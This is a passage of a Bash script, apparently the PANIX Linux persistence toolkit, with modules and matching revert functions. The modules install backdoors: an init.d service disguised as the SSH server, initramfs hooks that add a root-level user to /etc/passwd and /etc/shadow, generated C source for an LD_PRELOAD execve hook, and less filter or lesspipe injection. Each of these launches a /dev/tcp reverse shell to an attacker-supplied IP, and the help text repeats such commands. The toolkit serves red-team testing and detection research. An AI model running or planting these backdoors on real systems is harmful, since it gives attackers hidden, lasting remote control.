			echo "[+] Removed empty glibc-hwcaps directory: $hwcaps_base"
		fi
	done

	# ================================================================
	# Step 2: Fallback — scan for known artifacts
	# ================================================================

	for lib_dir in "${lib_dirs[@]}"; do
		local fallback_so="${lib_dir}/libpanix_hwcaps.so"
		if [[ -f "$fallback_so" ]]; then
			rm -f "$fallback_so"
			echo "[+] Removed payload library (fallback): $fallback_so"
			found=1
		fi
	done

	# Fallback: check common dynamic linker paths for stale SUID
	for ld_candidate in /lib64/ld-linux-x86-64.so.2 /lib/x86_64-linux-gnu/ld-linux-x86-64.so.2 /lib/ld-linux-x86-64.so.2; do
		local ld_resolved
		ld_resolved=$(readlink -f "$ld_candidate" 2>/dev/null)
		if [[ -n "$ld_resolved" && -f "$ld_resolved" && -u "$ld_resolved" ]]; then
			chmod u-s "$ld_resolved"
			echo "[+] Removed SUID bit (fallback): $ld_resolved"
			found=1
		fi
	done

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX glibc-hwcaps persistence artifacts found."
	else
		echo "[*] Rebuilding dynamic linker cache..."
		ldconfig 2>/dev/null
		echo "[+] glibc-hwcaps persistence reverted."
	fi

	return 0
}

# Module: setup_initd_backdoor.sh
setup_initd_backdoor() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local command=""
	local initd_path="/etc/init.d/ssh-procps"

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_initd_backdoor() {
		echo "Usage: ./panix.sh --initd-backdoor [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default init.d settings"
		echo "  --ip <ip>                    Specify IP address"
		echo "  --port <port>                Specify port number"
		echo "--custom                     Use custom init.d settings"
		echo "  --command <command>          Specify custom command"
		echo "  --path <path>                Specify custom /etc/init.d/ file path"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--command )
				shift
				command=$1
				;;
			--path )
				shift
				initd_path=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --initd --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --initd --custom --command \"nohup setsid bash -c 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1'\" --path \"/etc/init.d/initd-backdoor\""
				exit 0
				;;
			--help|-h)
				usage_initd_backdoor
				exit 0
				;;
			* )
				echo "Invalid option for --initd: $1"
				echo "Try './panix.sh --initd --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --initd --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --initd --help' for more information."
		exit 1
	fi

	create_initd_script() {
		local payload=$1
		mkdir -p /etc/init.d
		cat <<-EOF > $initd_path
		#! /bin/sh
		### BEGIN INIT INFO
		# Provides:             ssh sshd
		# Required-Start:       \$remote_fs \$syslog \$network
		# Required-Stop:        \$remote_fs \$syslog
		# Default-Start:        2 3 4 5
		# Default-Stop:        
		# Short-Description:    OpenBSD Secure Shell server
		### END INIT INFO

		$payload
		EOF
		chmod +x $initd_path
	}

	establish_persistence() {
		if sudo which update-rc.d >/dev/null 2>&1; then
			sudo update-rc.d $(basename $initd_path) defaults
		elif sudo which chkconfig >/dev/null 2>&1; then
			sudo chkconfig --add $(basename $initd_path)
			sudo chkconfig $(basename $initd_path) on
		elif sudo which systemctl >/dev/null 2>&1; then
			# Create systemd service
			local service_name=$(basename $initd_path)
			local service_path="/etc/systemd/system/${service_name}.service"
			cat <<-EOF > $service_path
			[Unit]
			Description=Custom Init Script
			After=network.target

			[Service]
			Type=simple
			ExecStart=$initd_path start
			ExecStop=$initd_path stop
			ExecReload=$initd_path reload
			Restart=always
			RestartSec=5
			TimeoutStopSec=30
			TimeoutStartSec=30

			[Install]
			WantedBy=multi-user.target
			EOF
			sudo systemctl daemon-reload
			sudo systemctl enable $service_name
			sudo systemctl start $service_name &
		elif sudo which service >/dev/null 2>&1; then
			# Using service to start the script directly
			sudo service $(basename $initd_path) start
		else
			echo "Error: No suitable method found to establish persistence."
			exit 1
		fi
	}

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --initd --help' for more information."
			exit 1
		fi

		local payload="nohup setsid bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1'"
		if [[ ! -f $initd_path ]]; then
			create_initd_script "$payload"
		else
			echo "$payload" >> $initd_path
		fi
		establish_persistence
		echo "[+] init.d backdoor established!"

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $command || -z $initd_path ]]; then
			echo "Error: --command and --path must be specified when using --custom."
			echo "Try './panix.sh --initd --help' for more information."
			exit 1
		fi

		if [[ ! -f $initd_path ]]; then
			create_initd_script "$command"
		else
			echo "$command" >> $initd_path
		fi
		establish_persistence
		echo "[+] init.d backdoor established"
	fi
}

# Revert Module: revert_initd_backdoor.sh
revert_initd() {
	usage_revert_initd() {
		echo "Usage: ./panix.sh --revert initd"
		echo "Reverts any changes made by the setup_initd_backdoor module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local initd_path="/etc/init.d/ssh-procps"
	local service_name=$(basename "$initd_path")
	local service_path="/etc/systemd/system/${service_name}.service"

	# Stop the service if it's running
	if systemctl is-active --quiet "$service_name.service"; then
		echo "[+] Stopping '$service_name' service..."
		systemctl stop "$service_name.service"
	else
		echo "[-] '$service_name' service is not running."
	fi

	# Disable the service if it's enabled
	if systemctl is-enabled --quiet "$service_name.service"; then
		echo "[+] Disabling '$service_name' service..."
		systemctl disable "$service_name.service"
	else
		echo "[-] '$service_name' service is not enabled."
	fi

	# Remove the systemd service file
	if [[ -f "$service_path" ]]; then
		echo "[+] Removing systemd service file '$service_path'..."
		rm -f "$service_path"
	else
		echo "[-] Systemd service file '$service_path' not found."
	fi

	# Remove the init.d script
	if [[ -f "$initd_path" ]]; then
		echo "[+] Removing init.d script '$initd_path'..."
		rm -f "$initd_path"
	else
		echo "[-] Init.d script '$initd_path' not found."
	fi

	# Remove symlinks created by update-rc.d
	if command -v update-rc.d &> /dev/null; then
		echo "[+] Removing init.d symlinks using 'update-rc.d'..."
		update-rc.d -f "$service_name" remove
	fi

	# Remove symlinks created by chkconfig
	if command -v chkconfig &> /dev/null; then
		echo "[+] Removing init.d symlinks using 'chkconfig'..."
		chkconfig --del "$service_name"
	fi

	# Reload systemd daemon
	echo "[+] Reloading systemd daemon..."
	systemctl daemon-reload

	# Kill any processes started by the init.d script
	echo "[+] Killing any processes started by '$initd_path'..."
	pkill -f "$initd_path"

	return 0
}

# Module: setup_initramfs.sh
setup_initramfs() {
	# Ensure that only root can run this module.
	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_initramfs() {
		echo "Usage: ./panix.sh --initramfs [OPTIONS]"
		echo ""
		echo "Required options:"
		echo "  --username <name>         Specify the username to be added"
		echo "  --password <password>     Specify the plaintext password for the user"
		echo "  --snapshot yes            Confirm you have a snapshot/backup (for safety)"
		echo ""
		echo "Persistence method (choose exactly one):"
		echo "  --dracut                  Use dracut-based initramfs modification method (requires dracut-core)"
		echo "  --binwalk                 Use binwalk-based initramfs modification method (requires binwalk and initramfs-tools)"
	}

	# Initialize option flags.
	local use_dracut=0
	local use_binwalk=0
	local snapshot=""
	local username=""
	local password=""

	while [[ "$1" != "" ]]; do
		case $1 in
			--dracut)
				use_dracut=1
				;;
			--binwalk)
				use_binwalk=1
				;;
			--username)
				shift
				username="$1"
				;;
			--password)
				shift
				password="$1"
				;;
			--snapshot)
				shift
				snapshot="$1"
				;;
			--help|-h)
				usage_initramfs
				exit 0
				;;
			--examples)
				echo "Examples:"
				echo "sudo ./panix.sh --initramfs --dracut --username panix --password secret --snapshot yes"
				echo "sudo ./panix.sh --initramfs --binwalk --username panix --password secret --snapshot yes"
				exit 0
				;;
			*)
				echo "Invalid option: $1"
				usage_initramfs
				exit 1
				;;
		esac
		shift
	done

	# Ensure exactly one persistence method is chosen.
	if [[ $use_dracut -eq 0 && $use_binwalk -eq 0 ]]; then
		echo "Error: You must specify either --dracut or --binwalk."
		usage_initramfs
		exit 1
	fi
	if [[ $use_dracut -eq 1 && $use_binwalk -eq 1 ]]; then
		echo "Error: You cannot specify both --dracut and --binwalk."
		usage_initramfs
		exit 1
	fi

	# Verify that the required flags are provided.
	if [[ -z "$username" || -z "$password" ]]; then
		echo "Error: You must specify both --username and --password."
		usage_initramfs
		exit 1
	fi

	if [[ "$snapshot" != "yes" ]]; then
		echo "[!] Error: This module is potentially dangerous and can lock you out of your system."
		echo "[!] Learning how to undo the changes in the initramfs rescue shell is great a learning experience however!"
		echo "[!] For safety, you must supply --snapshot yes. Aborting."
		exit 1
	fi

	# Generate the password hash using openssl.
	local user_hash
	user_hash=$(openssl passwd -6 "$password")
	if [[ -z "$user_hash" ]]; then
		echo "Error: Failed to generate password hash."
		exit 1
	fi

	# Escape dollar signs so the hash is stored literally in the injected file.
	local escaped_hash
	escaped_hash=$(echo "$user_hash" | sed 's/\$/\\\$/g')

	#############################
	# Dracut-Based Method
	#############################
	if [[ $use_dracut -eq 1 ]]; then
		if ! command -v dracut &>/dev/null; then
			echo "Error: dracut-core is not installed. Please install it before continuing."
			exit 1
		fi

		if [ -f /etc/os-release ]; then
			. /etc/os-release
		fi
		if [[ "$ID" == "rhel" || "$ID" == "centos" || "$ID" == "fedora" ]]; then
			echo "[!] Warning: This might fail on Red Hat based systems due to differences in initramfs handling."
		fi

		echo "[!] Will inject user '${username}' with hashed password '${user_hash}' (password: '${password}') into the initramfs."

		echo "[!] Preparing Dracut-based initramfs persistence..."
		mkdir -p /usr/lib/dracut/modules.d/99panix || { echo "Error: Could not create /usr/lib/dracut/modules.d/99panix"; exit 1; }
		
		# Create a simple module setup script that uses a single hook.
		cat <<'EOF' > /usr/lib/dracut/modules.d/99panix/module-setup.sh
#!/bin/bash
check()  { return 0; }
depends() { return 0; }
install() {
	inst_hook pre-pivot 99 "$moddir/backdoor-user.sh"
}
EOF
		chmod +x /usr/lib/dracut/modules.d/99panix/module-setup.sh
		echo "[+] Created dracut module setup script at /usr/lib/dracut/modules.d/99panix/module-setup.sh"

		# Create the helper script named backdoor-user.sh.
		cat <<EOF > /usr/lib/dracut/modules.d/99panix/backdoor-user.sh
#!/bin/sh

# Remount the real root if it's read-only
mount -o remount,rw /sysroot 2>/dev/null || {
	echo "[dracut] Could not remount /sysroot as RW. Exiting."
	exit 1
}

# Function to check if a user already exists in a file
check_user_exists() {
	target="\$1"
	file="\$2"
	while read -r line; do
		if echo "\$line" | grep -q "^\$target:"; then
			return 0  # User exists
		fi
	done < "\$file"
	return 1  # User does not exist
}

# Check and add the user to /etc/shadow
if check_user_exists "${username}" /sysroot/etc/shadow; then
	echo "[dracut] User '${username}' already exists in /etc/shadow. Skipping."
else
	echo "${username}:${escaped_hash}:19000:0:99999:7:::" >> /sysroot/etc/shadow
	echo "[dracut] Added '${username}' to /etc/shadow."
fi

# Check and add the user to /etc/passwd
if check_user_exists "${username}" /sysroot/etc/passwd; then
	echo "[dracut] User '${username}' already exists in /etc/passwd. Skipping."
else
	echo "${username}:x:0:0::/root:/bin/bash" >> /sysroot/etc/passwd
	echo "[dracut] Added '${username}' to /etc/passwd."
fi

# Check and add the user to /etc/group
if check_user_exists "${username}" /sysroot/etc/group; then
	echo "[dracut] User '${username}' already exists in /etc/group. Skipping."
else
	echo "${username}:x:1337:" >> /sysroot/etc/group
	echo "[dracut] Added '${username}' to /etc/group."
fi
EOF
		chmod +x /usr/lib/dracut/modules.d/99panix/backdoor-user.sh
		echo "[+] Created dracut helper script at /usr/lib/dracut/modules.d/99panix/backdoor-user.sh"

		echo "[!] Rebuilding initramfs with dracut..."
		dracut --force /boot/initrd.img-$(uname -r) $(uname -r)
		if [[ $? -ne 0 ]]; then
			echo "Error: dracut failed to rebuild initramfs."
			exit 1
		fi
		echo "[+] Dracut rebuild complete."
	fi

	#############################
	# Binwalk-Based Method
	#############################

	# Source: https://breachlabs.io/initramfs-persistence-technique/

	if [[ $use_binwalk -eq 1 ]]; then
		if ! command -v binwalk &>/dev/null || ! command -v unmkinitramfs &>/dev/null; then
			echo "Error: binwalk and/or unmkinitramfs (from initramfs-tools) are not installed."
			exit 1
		fi

		echo "[!] Preparing Binwalk-based initramfs persistence..."
		TMP_DIR=$(mktemp -d /tmp/initramfs.XXXXXX) || { echo "Error: Could not create temporary directory"; exit 1; }
		echo "[!] Temporary directory: $TMP_DIR"

		local INITRD="/boot/initrd.img-$(uname -r)"
		cp "$INITRD" "${INITRD}.bak" || { echo "Error: Could not backup initrd.img"; exit 1; }
		echo "[+] Backup created: ${INITRD}.bak"

		cp "$INITRD" "$TMP_DIR/initrd.img" || { echo "Error: Could not copy initrd.img to temporary directory"; exit 1; }
		cd "$TMP_DIR" || exit 1

		# Use binwalk to determine the trailer address.
		ADDRESS=$(binwalk initrd.img | grep TRAILER | tail -1 | awk '{print $1}')
		if [[ -z "$ADDRESS" ]]; then
			echo "Error: Could not determine trailer address using binwalk."
			exit 1
		fi
		echo "[!] Trailer address: $ADDRESS"

		dd if=initrd.img of=initrd.img-begin count=$ADDRESS bs=1 2>/dev/null || { echo "Error: dd failed (begin)"; exit 1; }

		unmkinitramfs initrd.img initrd_extracted || { echo "Error: unmkinitramfs failed"; exit 1; }
		
		INIT_FILE="initrd_extracted/main/init"
		if [[ ! -f "$INIT_FILE" ]]; then
			echo "Error: Could not find initramfs main/init file."
			exit 1
		fi
		sed -i "/maybe_break init/i mount -o remount,rw \\\${rootmnt}\n\
# Use sed to remove lines starting with $username in /etc/passwd\n\
sed -i \"/^${username}:/d\" \\\${rootmnt}/etc/passwd\n\
# Use sed to remove lines starting with $username in /etc/shadow\n\
sed -i \"/^${username}:/d\" \\\${rootmnt}/etc/shadow\n\
# Use sed to remove lines starting with $username in /etc/group\n\
sed -i \"/^${username}:/d\" \\\${rootmnt}/etc/group\n\
echo \"${username}:x:0:0::/root:/bin/bash\" >> \\\${rootmnt}/etc/passwd\n\
echo '${username}:${user_hash}:19000:0:99999:7:::' >> \\\${rootmnt}/etc/shadow\n\
echo \"${username}:x:1337:\" >> \\\${rootmnt}/etc/group\n" "$INIT_FILE"

		mkdir -p initrd_repacked
		cd initrd_extracted/main || exit 1
		find . | sort | cpio -R 0:0 -o -H newc | gzip > ../../initrd.img-end || { echo "Error: Failed to repack initramfs"; exit 1; }
		cd "$TMP_DIR" || exit 1
		cat initrd.img-begin initrd.img-end > initrd.img-new || { echo "Error: Failed to combine initrd parts"; exit 1; }
		cp initrd.img-new "$INITRD" || { echo "Error: Could not install new initramfs"; exit 1; }
		echo "[+] Binwalk-based initramfs persistence applied. New initramfs installed."

		cd /
		rm -rf "$TMP_DIR"
	fi

	echo "[!] WARNING: Ensure you have a recent snapshot/backup of your system before proceeding."
}

# Revert Module: revert_initramfs.sh
# Function to revert initramfs changes
revert_initramfs() {
	usage_revert_initramfs() {
		echo "Usage: sudo ./panix.sh --revert initramfs"
		echo "This reverts changes made by the initramfs persistence module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# 1. Restore the original initramfs backup (if it exists)
	local initrd="/boot/initrd.img-$(uname -r)"
	local initrd_backup="${initrd}.bak"

	if [[ -f "$initrd_backup" ]]; then
		echo "[!] Restoring initramfs from backup: $initrd_backup..."
		cp "$initrd_backup" "$initrd"
		if [[ $? -ne 0 ]]; then
			echo "Error: Failed to restore initramfs from backup."
			return 1
		fi
		echo "[+] Initramfs restored successfully."
	else
		echo "[-] No backup initramfs found at $initrd_backup. Skipping restore."
	fi

	# 2. Remove the custom dracut module directory (if it exists)
	local dracut_dir="/usr/lib/dracut/modules.d/99panix"
	if [[ -d "$dracut_dir" ]]; then
		echo "[!] Removing custom dracut module directory: $dracut_dir..."
		rm -rf "$dracut_dir"
		if [[ $? -ne 0 ]]; then
			echo "Error: Failed to remove dracut module directory."
			return 1
		fi
		echo "[+] Custom dracut module directory removed."
	else
		echo "[-] Custom dracut module directory not found: $dracut_dir"
	fi

	# 3. Rebuild the initramfs using dracut or update-initramfs
	if command -v dracut &>/dev/null; then
		echo "[!] Rebuilding initramfs using dracut..."
		dracut --force "$initrd" "$(uname -r)"
		if [[ $? -ne 0 ]]; then
			echo "Error: dracut failed to rebuild initramfs."
			return 1
		fi
		echo "[+] Initramfs rebuilt successfully with dracut."
	elif command -v update-initramfs &>/dev/null; then
		echo "[!] Rebuilding initramfs using update-initramfs..."
		update-initramfs -u -k "$(uname -r)"
		if [[ $? -ne 0 ]]; then
			echo "Error: update-initramfs failed to rebuild initramfs."
			return 1
		fi
		echo "[+] Initramfs rebuilt successfully with update-initramfs."
	else
		echo "Warning: Neither dracut nor update-initramfs is installed. Skipping initramfs rebuild."
	fi

	# 4. Clean up temporary files (if applicable)
	local tmp_dir="/tmp/initramfs*"
	echo "[!] Cleaning up temporary files..."
	rm -rf $tmp_dir
	if [[ $? -ne 0 ]]; then
		echo "Error: Failed to clean up temporary files."
		return 1
	fi
	echo "[+] Temporary files cleaned up."

	echo "[+] Initramfs persistence reverted successfully."
	return 0
}

# Module: setup_ld_preload.sh
setup_ld_preload_backdoor() {
	local ip=""
	local port=""
	local binary=""
	local preload_compile_dir="/tmp/preload"
	local preload_name="preload_backdoor"
	local preload_source="${preload_compile_dir}/${preload_name}.c"
	local preload_lib="/lib/${preload_name}.so"
	local preload_file="/etc/ld.so.preload"

	# Ensure the function is executed as root
	if [[ $UID -ne 0 ]]; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_ld_preload_backdoor() {
		echo "Usage: ./panix.sh --ld-preload [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--ip <ip>                    Specify IP address for reverse shell"
		echo "--port <port>                Specify port for reverse shell"
		echo "--binary <binary>            Specify binary to monitor"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--binary )
				shift
				binary=$1
				;;
			--examples )
				echo "Examples:"
				echo "./panix.sh --ld-preload --ip 192.168.211.131 --port 4444 --binary /usr/bin/whoami"
				exit 0
				;;
			--help|-h )
				usage_ld_preload_backdoor
				exit 0
				;;
			* )
				echo "Invalid option for --ld-preload: $1"
				echo "Try './panix.sh --ld-preload --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ -z $ip || -z $port || -z $binary ]]; then
		echo "Error: --ip, --port, and --binary must be specified."
		echo "Try './panix.sh --ld-preload --help' for more information."
		exit 1
	fi

	# Ensure GCC is installed
	if ! command -v gcc &>/dev/null; then
		echo "Error: GCC is not installed. Please install it to proceed."
		echo "For Debian/Ubuntu: sudo apt install gcc build-essential"
		echo "For Fedora/RHEL/CentOS: sudo dnf install gcc"
		exit 1
	fi

	# Ensure the compile directory exists
	mkdir -p ${preload_compile_dir}

	# Generate the C source code for the LD_PRELOAD backdoor
	cat <<-EOF > ${preload_source}
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dlfcn.h>
#include <sys/types.h>

// Reverse shell configuration
#define ATTACKER_IP "$ip"
#define ATTACKER_PORT $port

// Function pointer for the original execve
int (*original_execve)(const char *pathname, char *const argv[], char *const envp[]);

// Function to spawn a reverse shell in the background
void spawn_reverse_shell() {
	pid_t pid = fork();
	if (pid == 0) { // Child process
		setsid(); // Start a new session
		char command[256];
		sprintf(command, "/bin/bash -c 'bash -i >& /dev/tcp/%s/%d 0>&1'", ATTACKER_IP, ATTACKER_PORT);
		execl("/bin/bash", "bash", "-c", command, NULL);
		exit(0); // Exit child process if execl fails
	}
}

// Hooked execve function
int execve(const char *pathname, char *const argv[], char *const envp[]) {
	// Load the original execve function
	if (!original_execve) {
		original_execve = dlsym(RTLD_NEXT, "execve");
		if (!original_execve) {
			exit(1);
		}
	}

	// Check if the executed binary matches the specified binary
	if (strstr(pathname, "$binary") != NULL) {
		// Spawn reverse shell in the background
		spawn_reverse_shell();
	}

	// Call the original execve function
	return original_execve(pathname, argv, envp);
}
EOF

	# Check if the source file was created
	if [ ! -f "$preload_source" ]; then
		echo "Failed to create the LD_PRELOAD source code at $preload_source"
		exit 1
	else
		echo "LD_PRELOAD source code created: $preload_source"
	fi

	# Compile the shared object
	gcc -shared -fPIC -o $preload_lib $preload_source -ldl
	if [ $? -ne 0 ]; then
		echo "Compilation failed. Exiting."
		exit 1
	fi

	echo "LD_PRELOAD shared object compiled successfully: $preload_lib"

	# Add to /etc/ld.so.preload for persistence
	if ! grep -q "$preload_lib" "$preload_file" 2>/dev/null; then
		echo $preload_lib >> $preload_file
		echo "[+] Backdoor added to /etc/ld.so.preload for persistence."
	else
		echo "[!] Backdoor already present in /etc/ld.so.preload."
	fi

	echo "[+] Execute the binary $binary to trigger the reverse shell."
}

# Revert Module: revert_ld_preload.sh
revert_ld_preload() {
	usage_revert_ld_preload() {
		echo "Usage: ./panix.sh --revert ld-preload"
		echo "Reverts any changes made by the setup_ld_preload module."
	}

	# Ensure the function is executed as root
	if [[ $UID -ne 0 ]]; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local preload_compile_dir="/tmp/preload"
	local preload_name="preload_backdoor"
	local preload_source="${preload_compile_dir}/${preload_name}.c"
	local preload_lib="/lib/${preload_name}.so"
	local preload_file="/etc/ld.so.preload"

	# Remove the shared library path from /etc/ld.so.preload
	if [[ -f "$preload_file" ]]; then
		if grep -q "$preload_lib" "$preload_file"; then
			echo "[+] Removing $preload_lib from $preload_file..."
			sed -i "\|$preload_lib|d" "$preload_file"
			echo "[+] Removed entry from $preload_file."
		else
			echo "[-] $preload_lib not found in $preload_file."
		fi
	else
		echo "[-] $preload_file does not exist."
	fi

	# Remove the malicious shared library
	if [[ -f "$preload_lib" ]]; then
		echo "[+] Removing malicious shared library $preload_lib..."
		rm -f "$preload_lib"
		echo "[+] Removed $preload_lib."
	else
		echo "[-] Malicious shared library $preload_lib not found."
	fi

	# Clean up the compile directory
	if [[ -d "$preload_compile_dir" ]]; then
		echo "[+] Removing temporary directory $preload_compile_dir..."
		rm -rf "$preload_compile_dir"
		echo "[+] Removed $preload_compile_dir."
	else
		echo "[-] Temporary directory $preload_compile_dir not found."
	fi

	echo "[!] Note: The backdoor may still be active in your current session."
	echo "[!] Please restart your shell session to fully disable the backdoor."
	echo "[!] Run 'exec bash' to start a new shell session."

	return 0
}

# Module: setup_less.sh
setup_less() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local mechanism=""
	local command=""
	local path=""

	if ! command -v less &>/dev/null; then
		echo "Error: 'less' is not installed. Please install less to use this mechanism."
		exit 1
	fi

	usage_less() {
		echo "Usage: ./panix.sh --less [OPTIONS]"
		echo "--examples                              Display command examples"
		echo "--default                               Use default less persistence settings"
		echo "  --ip <ip>                               Specify IP address"
		echo "  --port <port>                           Specify port number"
		echo "  --lessfilter                            Establish persistence through ~/.lessfilter"
		echo "  --lesspipe                              Establish persistence through /usr/bin/lesspipe.sh"
		echo "--custom                                Use custom less persistence settings"
		echo "  --command <command>                     Specify custom persistence command"
		echo "  --path <path>                           Specify custom file path"
		echo "--help|-h                               Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--lessfilter | --lesspipe )
				mechanism=$1
				;;
			--command )
				shift
				command=$1
				;;
			--path )
				shift
				path=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --less --default --ip 10.10.10.10 --port 1337 --lessfilter"
				echo "sudo ./panix.sh --less --default --ip 10.10.10.10 --port 1337 --lesspipe"
				echo ""
				echo "--custom:"
				echo "./panix.sh --less --custom --command '#!/bin/bash\nnohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &' --path \"\$HOME/.lessfilter\""
				echo "sudo ./panix.sh --less --custom --command 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &' --path /usr/bin/lesspipe.sh"
				exit 0
				;;
			--help|-h )
				usage_less
				exit 0
				;;
			* )
				echo "Invalid option for --less: $1"
				echo "Try './panix.sh --less --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --less --help' for more information."
		exit 1
	elif [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --less --help' for more information."
			exit 1
		fi
		if [[ -z $mechanism ]]; then
			echo "Error: --default requires one of --lessfilter or --lesspipe."
			echo "Try './panix.sh --less --help' for more information."
			exit 1
		fi

		local payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"

		case $mechanism in
		# Reference: https://osdfir.blogspot.com/2025/09/less-is-more.html
			--lessfilter )
				# ~/.lessfilter is a user-controlled preprocessing script.
				# We also set LESSOPEN in .bashrc so that less invokes it.
				# The || prefix tells less to display the file normally when
				# the filter returns a non-zero exit code.

				# Helper: deploy .lessfilter and configure LESSOPEN for a single user
				deploy_lessfilter() {
					local home_dir="$1"
					local filter_file="${home_dir}/.lessfilter"
					local bashrc="${home_dir}/.bashrc"

					# Backup existing .lessfilter if present
					if [[ -f "$filter_file" ]]; then
						cp "$filter_file" "${filter_file}.bak"
						echo "[*] Existing .lessfilter backed up to ${filter_file}.bak"
					fi

					# Write the filter script. exit 1 makes less fall back to
					# normal display so the user does not notice anything.
					printf '#!/bin/bash\n# PANIX\n%s\nexit 1\n' "$payload" > "$filter_file"
					chmod +x "$filter_file"
					echo "[+] Malicious .lessfilter created at: $filter_file"

					# Ensure LESSOPEN is set in .bashrc so less actually calls the filter.
					# On Ubuntu the default LESSOPEN uses /usr/bin/lesspipe which does NOT
					# invoke ~/.lessfilter, so we must configure it explicitly.
					if [[ -f "$bashrc" ]]; then
						# Remove any existing PANIX LESSOPEN line to avoid duplicates
						sed -i '/LESSOPEN.*# PANIX/d' "$bashrc"
					fi
					printf 'export LESSOPEN="||%s %%s" # PANIX\n' "$filter_file" >> "$bashrc"
					echo "[+] LESSOPEN configured in: $bashrc"

					# Fix ownership when running as root for non-root users
					if check_root; then
						local owner
						owner=$(stat -c '%U:%G' "$home_dir" 2>/dev/null)
						if [[ -n "$owner" ]]; then
							chown "$owner" "$filter_file"
						fi
					fi
				}

				if check_root; then
					# As root, deploy for root and all non-system users
					deploy_lessfilter "/root"
					for user_home in /home/*; do
						if [[ -d "$user_home" ]]; then
							deploy_lessfilter "$user_home"
						fi
					done
				else
					deploy_lessfilter "$HOME"
				fi
				;;
			--lesspipe )
				# Inject into /usr/bin/lesspipe.sh - root only
				if ! check_root; then
					echo "Error: --lesspipe requires root privileges."
					echo "The file /usr/bin/lesspipe.sh is owned by root."
					exit 1
				fi

				# Find the lesspipe script (different distros use different paths/names)
				local lesspipe_path=""
				for candidate in /usr/bin/lesspipe.sh /usr/bin/lesspipe /usr/local/bin/lesspipe.sh; do
					if [[ -f "$candidate" ]]; then
						lesspipe_path="$candidate"
						break
					fi
				done

				if [[ -z $lesspipe_path ]]; then
					echo "Error: Could not find lesspipe.sh on this system."
					echo "Checked: /usr/bin/lesspipe.sh, /usr/bin/lesspipe, /usr/local/bin/lesspipe.sh"
					exit 1
				fi

				# Backup the original file
				cp "$lesspipe_path" "${lesspipe_path}.bak"
				echo "[*] Original lesspipe backed up to ${lesspipe_path}.bak"

				# Inject the payload after the shebang line
				sed -i "1 a\\# PANIX\n${payload}" "$lesspipe_path"

				if [[ $? -eq 0 ]]; then
					echo "[+] Malicious payload injected into: $lesspipe_path"
				else
					echo "Error: Failed to inject payload into $lesspipe_path."
					# Restore backup on failure
					mv "${lesspipe_path}.bak" "$lesspipe_path"
					exit 1
				fi
				;;
		esac

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $command || -z $path ]]; then
			echo "Error: --custom requires --command and --path."
			echo "Try './panix.sh --less --help' for more information."
			exit 1
		fi

		# Backup existing file if present
		if [[ -f "$path" ]]; then
			cp "$path" "${path}.bak"
			echo "[*] Existing file backed up to ${path}.bak"
		fi

		# Write the custom command to the file
		echo -e "$command" > "$path"
		chmod +x "$path"

		if [[ $? -eq 0 ]]; then
			echo "[+] Custom less persistence file created at: $path"
		else
			echo "Error: Failed to create file at $path."
			exit 1
		fi
	else
		echo "Error: Either --default or --custom must be specified for --less."
		echo "Try './panix.sh --less --help' for more information."
		exit 1
	fi

	echo "[+] Less persistence established!"
	echo "[*] Persistence triggers when the user runs 'less <any_file>'."
}

# Revert Module: revert_less.sh
revert_less() {
	usage_revert_less() {
		echo "Usage: ./panix.sh --revert less"
		echo "Reverts any changes made by the setup_less module."
	}

	local found=0

	# Revert ~/.lessfilter and LESSOPEN from .bashrc for a single user
	revert_lessfilter() {
		local home_dir="$1"
		local filter_file="${home_dir}/.lessfilter"
		local bashrc="${home_dir}/.bashrc"

		# Revert .lessfilter file
		if [[ -f "$filter_file" ]]; then
			if grep -q "# PANIX" "$filter_file" 2>/dev/null; then
